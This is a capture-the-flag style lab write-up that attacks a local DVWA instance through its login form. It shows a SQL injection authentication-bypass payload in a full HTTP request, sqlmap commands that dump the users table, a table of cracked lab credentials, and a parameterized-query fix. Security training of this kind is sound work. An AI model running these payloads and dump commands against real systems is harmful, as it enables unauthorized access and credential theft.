# Writeup 03 — SQL Injection & Authentication Bypass
**Project: The Insider Threat**

---

## Objective

With the recon and enumeration phases complete, exploitation starts with the login form — the most obvious entry point for authentication-related attacks. The goal was to test whether the username and password fields are vulnerable to SQL Injection and, if so, how far that vulnerability could be pushed.

---

## Initial Testing — Single Quote Probe

The first test on any login form is submitting a single quote `'` in the username field. If the input reaches the SQL query unsanitised, the single quote breaks the string delimiter and causes a MySQL syntax error in the response.

Submitted in the username field:
```
'
```

Response returned a MySQL error message in the page — confirming the input is being placed directly into a SQL query without any sanitisation. This is the fundamental test that tells you SQLi is present before writing any actual payload.

---

## Manual Exploitation — Burp Suite

Once confirmed, I intercepted the login POST request in Burp Suite and tested the authentication bypass payload in Repeater.

**Intercepted request (modified in Repeater):**
```http
POST /login.php HTTP/1.1
Host: 192.168.56.101
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=a8c3f12de901b4; security=low

username=admin'-- -&password=anything&Login=Login
```

**Response:**
```http
HTTP/1.1 302 Found
Location: index.php
```

A 302 redirect to `index.php` means the login succeeded. Admin access obtained with no valid password.

---

## How the Payload Works

The vulnerable server-side PHP query looks like this:

```php
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
```

When `admin'-- -` is submitted as the username, the resulting query becomes:

```sql
SELECT * FROM users WHERE username='admin'-- - AND password='anything'
```

In MySQL, `--` is a comment operator — everything after it is ignored by the database engine. The effective query the database actually executes is:

```sql
SELECT * FROM users WHERE username='admin'
```

The password check never runs. The query returns the admin record and authentication succeeds unconditionally.

---

## Automated Exploitation — SQLMap

With authentication bypass confirmed, I used SQLMap to go further — enumerate all databases and extract the full users table.

**Step 1 — Detect injection and enumerate databases:**
```bash
sqlmap -u 'http://192.168.56.101/vulnerabilities/sqli/?id=1&Submit=Submit' \
 --cookie='PHPSESSID=a8c3f12de901b4;security=low' \
 --dbs --batch --level=2 --risk=1
```

SQLMap confirmed MySQL backend and returned three databases: `dvwa`, `information_schema`, `mysql`.

**Step 2 — Dump the users table:**
```bash
sqlmap -u 'http://192.168.56.101/vulnerabilities/sqli/?id=1&Submit=Submit' \
 --cookie='PHPSESSID=a8c3f12de901b4;security=low' \
 -D dvwa -T users --dump --batch
```

Returned all five user records with MD5 password hashes. SQLMap automatically identified the hashes as MD5 and cracked several of them during the dump using its built-in dictionary. The remaining hashes were cracked offline in the hash cracking phase.

---

## What the Dump Revealed

| Username | MD5 Hash | Status |
|----------|----------|--------|
| admin | 5f4dcc3b5aa765d61d8327deb882cf99 | Cracked: `password` |
| gordonb | e99a18c428cb38d5f260853678922e03 | Cracked: `abc123` |
 | 8d3533d75ae2c3966d7e0d4fcc69216b | Cracked: `charley` |
| pablo | 0d107d09f5bbe40cade3de5c71e9e9b7 | Cracked: `letmein` |
| smithy | 5f4dcc3b5aa765d61d8327deb882cf99 | Cracked: `password` |

One observation even before cracking: `admin` and `smithy` share the **identical hash**. This reveals password reuse without cracking a single hash — a direct consequence of storing passwords without per-user salts.

---

## Impact

This is the most severe finding in the assessment. An unauthenticated attacker can:
1. Bypass login entirely with a one-line payload
2. Enumerate the full database structure
3. Extract all user credentials
4. Use those credentials for further attacks including credential stuffing against external services

No special tooling required. No elevated privileges required. Zero authentication.

---

## Fix

The complete and only reliable fix is **parameterized queries**:

```php
// Replace this (vulnerable):
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";

// With this (safe):
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = ? AND password = ?');
$stmt->execute([$username, $password]);
```

The `?` placeholders tell the database engine that the values are data — not code. A single quote in `$username` becomes a literal character. The query structure is fixed at prepare time and cannot be changed by user input, ever.

Additional hardening: least-privilege database accounts (SELECT/INSERT/UPDATE on application tables only — no access to `information_schema` or system databases), and a WAF as defence-in-depth.

---

_@kayShahbaaz (kayn0x)_